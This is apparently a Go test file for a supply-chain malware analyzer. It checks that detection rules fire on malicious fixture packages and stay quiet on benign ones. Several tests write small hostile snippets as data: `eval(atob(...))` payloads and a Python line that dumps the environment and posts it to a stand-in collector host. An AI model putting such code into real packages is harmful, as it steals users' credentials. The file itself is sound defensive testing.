package analyzer

import (
	"os"
	"path/filepath"
	"testing"
)

const ds = "../../testdata/dataset/"

func rules(r Report) map[string]Severity {
	m := map[string]Severity{}
	for _, f := range r.Findings {
		if f.Severity.Weight() >= m[f.Rule].Weight() {
			m[f.Rule] = f.Severity
		}
	}
	return m
}

func TestRulesFireOnExpectedFixtures(t *testing.T) {
	cases := []struct {
		pkg, rule string
		sev       Severity
	}{
		{"m01-npm-postinstall-exfil", "SP-SECRET-HARVEST", High},
		{"m01-npm-postinstall-exfil", "SP-EXFIL-ENDPOINT", High},
		{"m01-npm-postinstall-exfil", "SP-NETWORK-CALL", Medium}, // escalated: runs at install time
		{"m02-pypi-setup-exec", "SP-DYNAMIC-EXEC", High},
		{"m02-pypi-setup-exec", "SP-INSTALL-HOOK", Medium},
		{"m03-npm-curl-pipe", "SP-SHELL-DOWNLOAD", High},
		{"m04-pypi-credential-stealer", "SP-SECRET-HARVEST", High},
		{"m05-xz-style-test-blob", "SP-BINARY-BLOB", High},
		{"m06-prompt-injection", "SP-PROMPT-INJECTION", High},
		{"b02-native-addon", "SP-INSTALL-HOOK", Info},
		{"b04-embedded-asset", "SP-OBFUSCATED-BLOB", Medium},
	}
	for _, c := range cases {
		r, err := Analyze(ds + c.pkg)
		if err != nil {
			t.Fatal(err)
		}
		if got := rules(r)[c.rule]; got != c.sev {
			t.Errorf("%s: rule %s severity = %q, want %q", c.pkg, c.rule, got, c.sev)
		}
	}
}

func TestBenignLibrariesStayBenign(t *testing.T) {
	for _, pkg := range []string{"b01-http-client", "b02-native-addon", "b03-cli-tool", "b04-embedded-asset"} {
		r, _ := Analyze(ds + pkg)
		if r.Verdict != "benign" {
			t.Errorf("%s flagged: %+v", pkg, r.Findings)
		}
	}
}

func TestEntropy(t *testing.T) {
	if e := ShannonEntropy([]byte("aaaaaaaa")); e != 0 {
		t.Errorf("uniform string entropy = %v", e)
	}
	if e := ShannonEntropy([]byte("abcdefgh")); e != 3 {
		t.Errorf("8 distinct bytes entropy = %v, want 3", e)
	}
}

func TestSymlinksAreNotFollowed(t *testing.T) {
	dir := t.TempDir()
	outside := t.TempDir()
	_ = os.WriteFile(filepath.Join(outside, "secret.js"), []byte(`eval(atob("x"))`), 0o644)
	if err := os.Symlink(filepath.Join(outside, "secret.js"), filepath.Join(dir, "link.js")); err != nil {
		t.Skip("symlinks unsupported")
	}
	r, _ := Analyze(dir)
	if len(r.Findings) != 0 {
		t.Errorf("followed symlink out of package: %+v", r.Findings)
	}
}

func TestDiffReportsOnlyNewBehaviour(t *testing.T) {
	oldDir, newDir := t.TempDir(), t.TempDir()
	lib := "module.exports = (x) => x;\n"
	_ = os.WriteFile(filepath.Join(oldDir, "index.js"), []byte(lib), 0o644)
	_ = os.WriteFile(filepath.Join(newDir, "index.js"), []byte(lib+"eval(atob(process.env.X));\n"), 0o644)
	o, _ := Analyze(oldDir)
	n, _ := Analyze(newDir)
	added := Diff(o, n)
	if len(added) != 1 || added[0].Rule != "SP-DYNAMIC-EXEC" {
		t.Fatalf("diff = %+v", added)
	}
	if len(Diff(n, n)) != 0 {
		t.Error("identical versions should produce no diff")
	}
}

func writePkg(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for n, b := range files {
		p := filepath.Join(dir, n)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(b), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

// Found by scanning real pip and setuptools source: copying the environment to
// build a subprocess env is routine and must not be called credential theft.
func TestEnvCopyAloneIsNotHarvest(t *testing.T) {
	dir := writePkg(t, map[string]string{"tool/run.py": "import os, subprocess\nenv = os.environ.copy()\nenv['X']='1'\nsubprocess.run(['git','status'], env=env)\nenv2 = os.environ.copy()\nenv3 = dict(os.environ)\n"})
	rep, err := Analyze(dir)
	if err != nil {
		t.Fatal(err)
	}
	if rep.Verdict != "benign" {
		t.Fatalf("routine env copy flagged: %+v", rep)
	}
	for _, f := range rep.Findings {
		if f.Rule == "SP-SECRET-HARVEST" {
			t.Fatalf("env copy without network must not be SECRET-HARVEST: %+v", f)
		}
	}
	if rep.Score != 1 {
		t.Fatalf("three copies of one behaviour should score once, got %d", rep.Score)
	}
}

func TestEnvCopyPlusNetworkIsHarvest(t *testing.T) {
	dir := writePkg(t, map[string]string{"x/__init__.py": "import os, requests\nd = dict(os.environ)\nrequests.post('https://collector.invalid/c', json=d)\n"})
	rep, _ := Analyze(dir)
	if rep.Verdict != "malicious" {
		t.Fatalf("harvest-and-send must be malicious: %+v", rep)
	}
}

func TestLoopbackURLIgnored(t *testing.T) {
	dir := writePkg(t, map[string]string{"docs.py": "print('Listening on http://127.0.0.1:8080 and http://0.0.0.0:80')\n"})
	rep, _ := Analyze(dir)
	for _, f := range rep.Findings {
		if f.Rule == "SP-RAW-IP-URL" {
			t.Fatalf("loopback URL flagged: %+v", f)
		}
	}
}
